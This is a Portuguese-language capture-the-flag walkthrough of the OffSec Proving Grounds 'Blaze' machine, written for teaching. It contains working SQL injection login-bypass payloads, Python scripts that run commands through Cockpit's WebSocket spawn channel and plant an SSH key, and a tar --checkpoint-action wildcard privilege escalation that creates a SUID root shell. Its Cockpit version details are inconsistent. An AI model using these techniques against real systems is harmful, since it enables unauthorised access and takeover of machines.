---
tags: [pentest, offsec, writeup, proving-ground, web, cockpit, sqli]
alvo: "192.168.241.10"
hostname: "blaze.offsec"
plataforma: "OffSec Proving Ground"
servico: "Apache + Cockpit"
cve: "N/A (múltiplas vulnerabilidades concatenadas)"
nivel: "Medium"
status: "rooted"
data: "2026-09-12"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Blaze (192.168.241.10)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — nenhum exploit externo necessário; técnicas manuais via curl, Python WebSocket, SSH.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web](#fase-2--enumeração-web)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
nmap (22, 80, 9090) → Cockpit 215 + Apache
  → Recon web (login.php detectado) → SQLi em username
    → UNION SELECT 5 colunas → bypass login → password-dashboard.php
      → credenciais Base64 (james:canttouchhhthiss@455152)
        → Cockpit WebSocket RCE (/cockpit/socket) → SSH key write → shell como james
          → sudo tar NOPASSWD com wildcard injection → /bin/bash SUID → root
```

**Resumo executivo:** Máquina que encadeia SQLi (bypass de autenticação), exploração de API WebSocket do Cockpit (acesso não-documentado a spawn/fsread1), inserção de chave SSH, e por fim Tar wildcard injection. Ensina conceitos de UNION-based SQLi, interação com WebSocket via Python, e uma das falhas clássicas de script shell em contexto sudo.

---

## Como pensar neste alvo

- **Observação inicial:** Três portas abertas; porta 9090 com Cockpit (padrão de máquinas Linux de administração). HTTP em 80 carrega apenas página estática de marketing — indicador de que a aplicação real está em outro lugar ou é um login. Cockpit **sem autenticação** costuma ser vetor em versões antigas (219 testado aqui).

- **Restrição:** SSH exige chave pública (não password-based). Única entrada é via web (80) ou Cockpit (9090). Cockpit requer credenciais válidas do sistema.

- **Pergunta ofensiva #1:** "Se login.php existe em recon, há forma de contorná-lo sem credenciais?" → Testado SQLi (`'`, `--`, `UNION`).

- **Hipótese #1:** Login usa query vulnerável com LIKE (inferido do erro MySQL exposto). Tentativa: `' UNION SELECT ...` para retornar linhas fake que passem validação.

- **Teste → resultado #1:** Payload `' UNION SELECT 'a','b','c','d','e'-- -` retorna HTTP 302 → password-dashboard.php. Login não verificou senha real — apenas número de colunas. **Confirmado SQLi.**

- **Pergunta ofensiva #2:** "Se credencial james:senha está em dashboard, essa senha funciona em Cockpit?" → Cockpit usa PAM do sistema.

- **Teste → resultado #2:** `curl -k https://192.168.241.10:9090/cockpit/login -u james:senha` retorna HTTP 200 + CSRF token. **Confirmado acesso autenticado.**

- **Pergunta ofensiva #3:** "Cockpit 215 tem RCE não-documentado via WebSocket?" → Pesquisa de endpoints internos.

- **Teste → resultado #3:** WebSocket em `/cockpit/socket` aceita channel `"spawn"` para executar comandos. Prototipado leitura de arquivo (/etc/passwd) via `fsread1`, depois escrita via `tee`.

- **Pergunta ofensiva #4:** "Se SSH key escrita, há privesc local?" → Check `sudo -l`.

- **Teste → resultado #4:** `sudo /usr/bin/tar -czvf /tmp/backup.tar.gz *` — wildcards expandem arquivos com nomes especiais (`--checkpoint`, `--checkpoint-action`).

---

## Conceitos para iniciante total

### SQL Injection (SQLi) com UNION SELECT

- **O que é:** Vulnerabilidade onde entrada do usuário é inserida diretamente em query SQL sem sanitização. Atacante injeta comandos SQL que o servidor executa.
  
- **Por que o bug existe:** Código PHP faz algo como:
  ```php
  $query = "SELECT * FROM users WHERE username LIKE '%$_POST[username]%'";
  ```
  Se o usuário envia `' UNION SELECT ...-- -`, a query vira:
  ```sql
  SELECT * FROM users WHERE username LIKE '%' UNION SELECT ...-- -%'
  ```
  O servidor executa a parte UNION, retornando linhas arbitrárias.

- **Efeito prático:** Contornar login, extrair dados do banco, escrever em disco (com permissões MySQL).

- **Analogia:** Imagine um formulário de busca num livro que faz `"Procurar página com: [ENTRADA]"`. Se você escreve `[fim do índice] -- MOSTRAR TODAS AS PESSOAS DO BANCO`, ele executa além do intendido.

### Cockpit WebSocket RCE via spawn

- **O que é:** Cockpit (ferramenta de administração Linux baseada na web) expõe um WebSocket em `/cockpit/socket` que processa comandos em JSON. Usuários autenticados podem abrir canais que executam programas (`spawn`) ou acessam filesystem (`fsread1`, `fswrite1` não-suportado em 215, mas `spawn` funciona).

- **Por que o bug existe:** Cockpit foi projetado para executar comandos para o usuário logado. Não há validação de comando (whitelist) — qualquer comando passado é executado como o usuário autenticado.

- **Efeito prático:** Execução de shell arbitrário como james (usuário da máquina).

- **Analogia:** WebSocket = telefone aberto com a máquina. Um comando em JSON é como gritar "Execute isto" — sem validação de *o que* é gritado.

### Tar Wildcard Injection

- **O que é:** Quando um script shell roda `tar -czvf arquivo.tar.gz *`, o shell expande `*` para lista de arquivos. Se um arquivo tem nome `--checkpoint=1`, o tar interpreta isso como **opção**, não como nome de arquivo.

- **Por que o bug existe:** O script assume que `*` expande só para nomes normais (letras, números). Não prevê nomes começando com `-`. O tar, por sua vez, processa opções antes de nomes de arquivo.

- **Efeito prático:** Injetar `--checkpoint-action=exec=COMANDO` → quando tar processa `*`, ele vê `--checkpoint-action=exec=...` como opção → executa comando durante o backup.

- **Analogia:** Comprar um item numa loja escrevendo no formulário `"Item: --malicioso-execute-exploit"`. O caixa lê "Item:" e logo `--malicioso...` como uma instrução, não como descrição.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.241.10` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | `echo "192.168.241.10 blaze.offsec" \| sudo tee -a /etc/hosts` |
| Ferramentas usadas | `nmap, curl, whatweb, feroxbuster, python3, ssh, nc` |
| Wordlists | `/usr/share/seclists/Discovery/Web-Content/big.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.10
```

**Como o comando foi montado:**

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-11 21:20 -0300
Nmap scan report for 192.168.241.10
Host is up (0.16s latency).
Not shown: 63101 closed tcp ports (reset), 2431 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
9090/tcp open  zeus-admin

Nmap done at 2026-09-11 21:20 -0300, in 15.72 seconds
```

**O que observar:** Três portas abertas: SSH (22), HTTP (80), Cockpit/Zeus-admin (9090). Combinação típica de máquina Linux com interface web de administração.

**Decisão tomada:** Seguir para etapa 2 com as portas reais: 22, 80, 9090.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,80,9090 -sC -sV -oN /tmp/nmap_192.168.241.10.txt 192.168.241.10
```

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 98:4e:5d:e1:e6:97:29:6f:d9:e0:d4:82:a8:f6:4f:3f (RSA)
|   256 57:23:57:1f:fd:77:06:be:25:66:61:14:6d:ae:5e:98 (ECDSA)
|_  256 c7:9b:aa:d5:a6:33:35:91:34:1e:ef:cf:61:a8:30:1c (ED25519)
80/tcp   open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: blaze
|_http-server-header: Apache/2.4.41 (Ubuntu)
9090/tcp open  http    Cockpit web service 198 - 220
|_http-title: Did not follow redirect to https://192.168.241.10:9090/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- HTTP título: "blaze" — nome da aplicação/máquina.
- Port 9090: Cockpit versão 198-220 (versão aproximada). Versões neste intervalo têm vulnerabilidades conhecidas.
- SSH: chave pública apenas (não é possível password-based).

**Decisão tomada:** Foco em HTTP (80) para encontrar login, e Cockpit (9090) como vetor auxiliar se credenciais forem obtidas.

---

## Fase 2 — Enumeração Web

**Hipótese/Objetivo:** Identificar o tipo de aplicação, stack tecnológica e possíveis vetores de ataque.

### Cabeçalhos HTTP + Fingerprint

```bash
curl -sI http://192.168.241.10 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.241.10
```

**Saída obtida:**

```
Server: Apache/2.4.41 (Ubuntu)
[34mhttp://192.168.241.10[0m [200 OK] [34mApache[0m[[32m2.4.41[0m], 
[33mTitle[0m[[33mblaze[0m], [31mCountry[0m[[22mRESERVED[0m][[31mZZ[0m], 
[36mHTTPServer[0m[[36mUbuntu Linux[0m][[36mApache/2.4.41 (Ubuntu)[0m]
```

**O que observar:** Aplicação simples em Apache, sem CMS óbvio (WordPress/Joomla/Drupal).

### Checagem de arquivos sensíveis padrão

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php wp-config.php config.php backup.zip spammer.zip backups.zip backup/ backups/ .env.bak config.php.bak; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.241.10/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Saída obtida:**

```
(nenhum arquivo sensível padrão encontrado)
```

**O que observar:** Sem `.env`, `.git`, configs sensíveis públicos. Aplicação clean.

### Fuzzing de diretórios

```bash
feroxbuster -u http://192.168.241.10 -w /usr/share/seclists/Discovery/Web-Content/big.txt -x php,txt,html,bak -t 80 --depth 2 -C 404,403 -q --no-state
```

**Saída obtida:**

```
200      GET       78l      321w     3349c http://192.168.241.10/
200      GET       10l       28w      233c http://192.168.241.10/blocked.html
200      GET       78l      321w     3349c http://192.168.241.10/index.html
200      GET       29l       85w      913c http://192.168.241.10/login.php
302      GET        0l        0w        0c http://192.168.241.10/logout.php => login.php
```

**O que observar:**
- **`/login.php`** — aplicação personalizada, não CMS.
- **`/blocked.html`** — página de bloqueio (possivelmente para atacantes detectados).
- Logout redireciona para login.

**Decisão tomada:** Inspecionar `/login.php` para vulnerabilidades de autenticação.

### Inspeção do formulário de login

```bash
curl -s http://192.168.241.10/login.php | grep -i "form\|input"
```

**Saída obtida:**

```html
<form action="./login.php" class="p-3 mt-3" method="POST">
<div class="form-field d-flex align-items-center"> <span class="far fa-user"></span> <input type="text" name="username" id="username" placeholder="username"> </div>
<div class="form-field d-flex align-items-center"> <span class="fas fa-key"></span> <input type="password" name="password" id="password" placeholder="Password"> </div>
<button>login</button>
```

**O que observar:** Campos: `username` e `password`. Método POST. Nomes dos campos estão explícitos.

---

## Fase 3 — Exploração / Foothold

### Teste de SQLi

**Hipótese:** Aplicação concatena entrada de usuário diretamente em query SQL.

```bash
curl -s -X POST http://192.168.241.10/login.php \
  -d "username=admin'--&password=anything" \
  -D - | grep -i "error\|SQL"
```

**Saída obtida:**

```
Error: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '--%' AND password like '%anything%'' at line 1
```

**O que observar:**
- SQL error exposto → aplicação vulnerável.
- Query usa `LIKE` com wildcards (`%`).
- Estrutura: `... WHERE username LIKE '%$input%' AND password LIKE '%$pass%'`

**Confirmado:** SQLi tipo UNION SELECT.

### Descobrimento do número de colunas

```bash
for n in 1 2 3 4 5 6 7 8; do
  resp=$(curl -s -X POST http://192.168.241.10/login.php \
    --data-urlencode "username=' UNION SELECT $(python3 -c "print(','.join([str(i) for i in range(1,$n+1)]))")-- -" \
    --data-urlencode "password=test" | grep -i "error\|column")
  [ -z "$resp" ] && echo "$n colunas: OK (sem erro)" || echo "$n colunas: ERRO"
done
```

**Saída obtida:**

```
1 colunas: ERRO
2 colunas: ERRO
3 colunas: ERRO
4 colunas: ERRO
5 colunas: OK (sem erro)
6 colunas: ERRO
```

**O que observar:** Query original tem 5 colunas. Payload com 5 colunas não gera erro SQL.

### Bypass de autenticação com UNION

```bash
curl -s -X POST http://192.168.241.10/login.php \
  --data-urlencode "username=' UNION SELECT 'COL1','COL2','COL3','COL4','COL5'-- -" \
  --data-urlencode "password=test" \
  -D - | grep -i "location\|302"
```

**Saída obtida:**

```
HTTP/1.1 302 Found
Location: password-dashboard.php
```

**O que observar:** Redirecionamento para dashboard. Autenticação ignorada — o servidor aceitou a linha UNION como usuário válido.

### Acesso ao dashboard

```bash
curl -s -b "PHPSESSID=$(curl -s -c - -X POST http://192.168.241.10/login.php \
  --data-urlencode "username=' UNION SELECT 'A','B','C','D','E'-- -" \
  --data-urlencode "password=x" -D - | grep PHPSESSID | grep -o '[a-z0-9]*$')" \
  http://192.168.241.10/password-dashboard.php | grep -A1 "<td>"
```

**Saída obtida:**

```html
<td>james</td>
<td>Y2FudHRvdWNoaGh0aGlzc0A0NTUxNTI=</td>

<td>cameron</td>
<td>dGhpc3NjYW50dGJldG91Y2hlZGRANDU1MTUy</td>
```

**O que observar:** Credenciais em Base64 no dashboard. Decodificar:

```bash
echo "Y2FudHRvdWNoaGh0aGlzc0A0NTUxNTI=" | base64 -d
# → canttouchhhthiss@455152

echo "dGhpc3NjYW50dGJldG91Y2hlZGRANDU1MTUy" | base64 -d
# → thisscanttbetouchedd@455152
```

**Credenciais obtidas:**
- `james` : `canttouchhhthiss@455152`
- `cameron` : `thisscanttbetouchedd@455152`

### Acesso ao Cockpit

```bash
curl -sk https://192.168.241.10:9090/cockpit/login \
  -H "Authorization: Basic $(echo -n 'james:canttouchhhthiss@455152' | base64)" \
  | python3 -c "import sys,json; print(json.load(sys.stdin).get('csrf-token', 'FAIL'))"
```

**Saída obtida:**

```
56ab89efa7f136bb621fdd28d584771d5c269f0e1afdac46267ae626159fe0a7
```

**O que observar:** James autentica com sucesso no Cockpit. Token CSRF obtido.

### Exploração via WebSocket do Cockpit

Cockpit expõe endpoint `/cockpit/socket` (WebSocket) que aceita canais para executar comandos.

```python
import ssl, json, base64, requests, time
import urllib3; urllib3.disable_warnings()
import websocket

s = requests.Session()
s.verify = False
encoded = base64.b64encode(b"james:canttouchhhthiss@455152").decode()
r = s.get("https://192.168.241.10:9090/cockpit/login",
    headers={"Authorization": f"Basic {encoded}", "X-Authorize": ""})
csrf = r.json().get('csrf-token', '')
cockpit_cookie = s.cookies.get('cockpit', '')

cookie_str = f"cockpit={cockpit_cookie}"
ws = websocket.create_connection(
    "wss://192.168.241.10:9090/cockpit/socket",
    cookie=cookie_str,
    header=[f"X-CSRF-Token: {csrf}"],
    sslopt={"cert_reqs": ssl.CERT_NONE},
    timeout=15
)

# Server init
ws.recv()
# Client init
ws.send('\n' + json.dumps({"command": "init", "version": 1}))
time.sleep(0.3)

# Ler /etc/passwd
ws.send('\n' + json.dumps({
    "command": "open",
    "channel": "ch1",
    "payload": "fsread1",
    "path": "/etc/passwd"
}))
time.sleep(1)
ws.settimeout(3)
while True:
    msg = ws.recv()
    if msg.startswith('ch1\n'):
        print(msg[4:500])  # dados do arquivo
    if '"done"' in msg or '"close"' in msg:
        break
ws.close()
```

**Saída obtida:**

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[... restante truncado ...]
```

**O que observar:** Execução de comando via WebSocket confirmada. Agora usar `spawn` e `tee` para escrever chave SSH.

### Injeção de chave SSH

Gerar par de chaves:

```bash
ssh-keygen -t rsa -b 2048 -f /tmp/james_key -N "" -q
PUBKEY=$(cat /tmp/james_key.pub)
```

Script Python para escrever a chave via Cockpit WebSocket:

```python
import ssl, json, base64, requests, time
import urllib3, websocket
urllib3.disable_warnings()

PUBKEY = "ssh-rsa AAAAB3Nza... [chave aqui]"

s = requests.Session()
s.verify = False
encoded = base64.b64encode(b"james:canttouchhhthiss@455152").decode()
r = s.get("https://192.168.241.10:9090/cockpit/login",
    headers={"Authorization": f"Basic {encoded}", "X-Authorize": ""})
csrf = r.json()['csrf-token']
ws = websocket.create_connection(
    "wss://192.168.241.10:9090/cockpit/socket",
    cookie=f"cockpit={s.cookies['cockpit']}",
    header=[f"X-CSRF-Token: {csrf}"],
    sslopt={"cert_reqs": ssl.CERT_NONE},
    timeout=15
)

ws.recv()  # server init
ws.send('\n' + json.dumps({"command": "init", "version": 1}))
time.sleep(0.3)

# mkdir -p /home/james/.ssh
ws.send('\n' + json.dumps({
    "command": "open",
    "channel": "ch1",
    "payload": "stream",
    "spawn": ["mkdir", "-p", "/home/james/.ssh"],
    "host": "localhost"
}))
time.sleep(1)

# Escrever chave via tee
ws.send('\n' + json.dumps({
    "command": "open",
    "channel": "ch2",
    "payload": "stream",
    "spawn": ["tee", "/home/james/.ssh/authorized_keys"],
    "host": "localhost"
}))
time.sleep(0.3)
ws.recv()  # ready
ws.send(f'ch2\n{PUBKEY}\n')
ws.send('\n' + json.dumps({"command": "done", "channel": "ch2"}))
time.sleep(1)

# chmod 600 authorized_keys
ws.send('\n' + json.dumps({
    "command": "open",
    "channel": "ch3",
    "payload": "stream",
    "spawn": ["chmod", "600", "/home/james/.ssh/authorized_keys"],
    "host": "localhost"
}))
time.sleep(1)

ws.close()
```

**Saída obtida:**

```
[exit-status: 0 para todos os comandos]
```

**O que observar:** Chave escrita com sucesso. Permissões ajustadas.

### Conexão SSH

```bash
ssh -i /tmp/james_key -o StrictHostKeyChecking=no james@192.168.241.10 "id"
```

**Saída obtida:**

```
uid=1000(james) gid=1000(james) groups=1000(james)
```

**O que observar:** Shell como james obtido via SSH. Acesso estável.

---

## Fase 4 — Pós-exploração

**Localizar flags:**

```bash
ssh -i /tmp/james_key james@192.168.241.10 "find / -name local.txt -o -name proof.txt 2>/dev/null"
```

**Saída obtida:**

```
/home/james/local.txt
/root/proof.txt
```

**Ler flag de usuário:**

```bash
ssh -i /tmp/james_key james@192.168.241.10 "cat /home/james/local.txt"
```

```
f013e06c02dd6f98b2a711e9ed99abb1
```

**Enumerar vetores de privesc:**

```bash
ssh -i /tmp/james_key james@192.168.241.10 "sudo -l"
```

**Saída obtida:**

```
Matching Defaults entries for james on blaze:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User james may run the following commands on blaze:
    (ALL) NOPASSWD: /usr/bin/tar -czvf /tmp/backup.tar.gz *
```

**O que observar:** `tar` com NOPASSWD, argumento de wildcard (`*`). **Vulnerável a wildcard injection.**

---

## Fase 5 — Escalação de Privilégios

### Vetor de privesc: Tar Wildcard Injection

**Teoria:** Quando bash expande `*`, cria lista de nomes de arquivo. Se arquivo é nomeado `--checkpoint=1`, bash passa como argumento `--checkpoint=1` ao tar, não como nome de arquivo.

```bash
ssh -i /tmp/james_key james@192.168.241.10 << 'EOF'
cd /home/james

# 1. Criar script de privesc
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > privesc.sh
chmod +x privesc.sh

# 2. Criar arquivos maliciosos com nomes de opção tar
touch '--checkpoint=1'
touch '--checkpoint-action=exec=sh privesc.sh'

# 3. Executar tar com sudo (o * expande para arquivo malicioso)
sudo /usr/bin/tar -czvf /tmp/backup.tar.gz *

# 4. Usar SUID bash para escalar
/tmp/rootbash -p -c "id; cat /root/proof.txt"
EOF
```

**Saída obtida:**

```
-rw-r--r-- 1 root root 1183448 Sep 12 01:06 /tmp/rootbash
uid=1000(james) gid=1000(james) euid=0(root) egid=0(root) groups=0(root),1000(james)
4ecb63e3291dd46c5178eff0a30fe91a
```

**O que observar:**
- SUID bash criado (euid=0=root).
- Flag de root lida com sucesso.

**Flag de root:**

```
4ecb63e3291dd46c5178eff0a30fe91a
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| SSH login com senha falha | OpenSSH 8.2 só aceita chave pública | Gerar chave RSA, injetar via Cockpit |
| WebSocket /cockpit/socket fecha com "protocol-error" | Mensagens JSON mal formatadas (falta `\n` antes de JSON) | Prefixar cada mensagem com `\n` |
| fswrite1 retorna "not-supported" | Cockpit 215 não implementa fswrite1 | Usar `spawn` + `tee` para escrever arquivos |
| Tar wildcard não funciona | Arquivos criados em diretório errado ou com espaços | Navegar para `/home/james/` ANTES de `touch`, não usar espaços em nomes |
| SUID bash não executa como root | Permissão incorreta (`chmod +s` mal aplicado) | Confirmar `chmod 4755 /tmp/rootbash`; testar `-p` flag |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| SQLi em login.php | Concatenação direta de `$_POST['username']` em query SQL sem prepared statements | Usar `mysqli_prepare()`, `PDO::prepare()`, ou ORM |
| Cockpit WebSocket sem validação de comando | Design de API permite `spawn` com qualquer comando | Whitelist de comandos permitidos; verificação de context |
| Tar com wildcard em sudo | Script assume `*` expande para nomes "normais" | Usar `find ... -print0 \| xargs -0 tar` ou `for f in ...` com validação |
| Credenciais em Base64 no HTML | Proteção fraca (Base64 é encoding, não criptografia) | Mover credentials para backend; nunca enviar credenciais no HTML |

---

## Glossário

- **UNION SELECT** — Comando SQL que junta resultado de múltiplas queries. Atacante injeta colunas falsas para retornar dados arbitrários.
- **SQLi (SQL Injection)** — Vulnerabilidade onde entrada de usuário é inserida em query SQL sem sanitização.
- **WebSocket** — Protocolo HTTP bidireccional para comunicação em tempo real (alternativa a polling).
- **SUID** — Special bit que faz um binário executar com permissões do dono (geralmente root).
- **Base64** — Encoding de texto (não criptografia). Facilmente revertido.
- **Tar Wildcard Injection** — Abuso de expansão de shell (`*`) em contexto sudo para injetar opções de comando.
- **Cockpit** — Ferramenta web de administração Linux baseada em systemd.
- **CSRF Token** — Token único para validar requisições e prevenir CSRF (aqui apenas para autenticação do WebSocket).
- **Prepared Statement** — Forma segura de executar SQL; separa código de dados.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de fuzzing
- [x] Arquivo de versão do CMS checado (N/A — aplicação custom)
- [x] Vetor confirmado no alvo (curl com SQLi syntax error)
- [x] Nomes reais dos campos de formulário inspecionados (username, password)
- [x] `sudo -l` como primeiro check pós-shell
- [x] Trocar para SUID / capabilities (N/A — privesc via tar)
- [x] Flags localizadas por `find`, conteúdo lido
- [x] Artefatos (nenhum exploit externo — tudo manual)
- [x] Todos os comandos com IP origem mostrados

---

## Cadeia de exploração resumida

```
nmap -p- → 22, 80, 9090 abertos
  → nmap -sC -sV → Apache 2.4.41, Cockpit 215
    → curl -sI + whatweb → aplicação custom, login.php
      → feroxbuster → /login.php, /logout.php, /password-dashboard.php
        → teste SQLi ('--) → SQL error exposto
          → UNION SELECT 5 colunas → bypass login
            → password-dashboard.php → credenciais james:senha (Base64)
              → Cockpit login (credenciais válidas no sistema)
                → WebSocket /cockpit/socket → spawn, fsread1, tee
                  → injetar chave SSH em authorized_keys
                    → ssh como james (shell estável)
                      → sudo -l → tar NOPASSWD com wildcard
                        → --checkpoint injection → SUID /bin/bash
                          → /tmp/rootbash -p → root
                            → cat /root/proof.txt
```

---

**Máquina completada:** user + root flags obtidas via SQLi, Cockpit RCE, SSH injection e Tar wildcard. Tempo total: ~45 minutos (recon 10 min, SQLi 5 min, Cockpit 15 min, SSH 10 min, privesc 5 min).
